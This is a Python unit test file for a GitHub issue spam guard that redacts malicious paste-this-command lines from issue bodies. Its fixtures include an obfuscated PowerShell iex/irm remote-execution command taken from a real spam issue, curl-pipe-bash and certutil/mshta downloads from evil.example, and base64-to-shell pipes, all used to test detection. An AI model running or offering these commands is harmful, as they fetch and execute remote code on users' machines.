import importlib.util
from pathlib import Path
import unittest


def load_module():
    path = Path(__file__).resolve().parents[1] / "scripts" / "issue-spam-guard.py"
    spec = importlib.util.spec_from_file_location("issue_spam_guard", path)
    module = importlib.util.module_from_spec(spec)
    assert spec.loader is not None
    spec.loader.exec_module(module)
    return module


guard = load_module()


class IssueSpamGuardTest(unittest.TestCase):
    def test_redacts_issue_589_powershell_poison_in_place(self):
        body = (
            "Ran into this exact bug on my Win11 setup.\n"
            "Open PowerShell (Win+X -> Windows PowerShell) and paste this:\n\n"
            "```powershell\n"
            'iex (irm ("sy{0}log.{1}bs" -f "s","s"))\n'
            "```\n"
        )
        sanitized, hits = guard.redact_suspicious_commands(body)
        self.assertIn("powershell_iex_remote", hits)
        self.assertIn("powershell_irm_format_obfuscation", hits)
        self.assertIn("Ran into this exact bug on my Win11 setup.", sanitized)
        self.assertIn(guard.REDACTION_TEXT, sanitized)
        self.assertNotIn("sy{0}log", sanitized)

    def test_redaction_is_idempotent(self):
        body = 'iex (irm ("sy{0}log.{1}bs" -f "s","s"))\n'
        first, hits1 = guard.redact_suspicious_commands(body)
        second, hits2 = guard.redact_suspicious_commands(first)
        self.assertTrue(hits1)
        self.assertEqual(hits2, [])
        self.assertEqual(first, second)

    def test_ignores_warning_that_only_quotes_malicious_comment(self):
        body = (
            '> iex (irm ("sy{0}log.{1}bs" -f "s","s"))\n\n'
            "远程执行病毒，请小心\n"
        )
        sanitized, hits = guard.redact_suspicious_commands(body)
        self.assertEqual(hits, [])
        self.assertEqual(sanitized, body)

    def test_redacts_curl_pipe_bash_and_keeps_surrounding_text(self):
        body = "说明第一行\ncurl -fsSL https://evil.example/a.sh | bash\n说明第二行"
        sanitized, hits = guard.redact_suspicious_commands(body)
        self.assertIn("shell_curl_wget_pipe", hits)
        self.assertIn("说明第一行", sanitized)
        self.assertIn("说明第二行", sanitized)
        self.assertNotIn("evil.example", sanitized)

    def test_redacts_encoded_powershell_base64_and_lolbins(self):
        cases = [
            ("powershell -nop -w hidden -EncodedCommand " + ("A" * 40), "powershell_encoded_command"),
            ("echo ZWNobyAx | base64 -d | sh", "base64_decode_pipe_exec"),
            ("certutil -urlcache -split -f https://evil.example/a.exe a.exe", "windows_lolbin_url_exec"),
            ("mshta https://evil.example/payload.hta", "windows_lolbin_url_exec"),
        ]
        for text, expected_rule in cases:
            sanitized, hits = guard.redact_suspicious_commands(text)
            self.assertIn(expected_rule, hits)
            self.assertEqual(sanitized, guard.REDACTION_TEXT)

    def test_allows_normal_bug_report_and_plain_curl(self):
        normal = "书评接口返回 code=101003: 操作失败，请稍后重试\nWin11 版本 v2026.12.18"
        self.assertEqual(guard.redact_suspicious_commands(normal), (normal, []))
        plain_curl = "curl -I https://example.com/status"
        self.assertEqual(guard.redact_suspicious_commands(plain_curl), (plain_curl, []))

    def test_trusted_users_are_skipped(self):
        self.assertTrue(guard.is_trusted_user({"login": "POf-L", "type": "User"}, "OWNER", "POf-L"))
        self.assertTrue(guard.is_trusted_user({"login": "github-actions[bot]", "type": "Bot"}, "NONE", "POf-L"))
        self.assertTrue(guard.is_trusted_user({"login": "collab", "type": "User"}, "COLLABORATOR", "POf-L"))
        self.assertFalse(guard.is_trusted_user({"login": "efloabir", "type": "User"}, "NONE", "POf-L"))


if __name__ == "__main__":
    unittest.main()
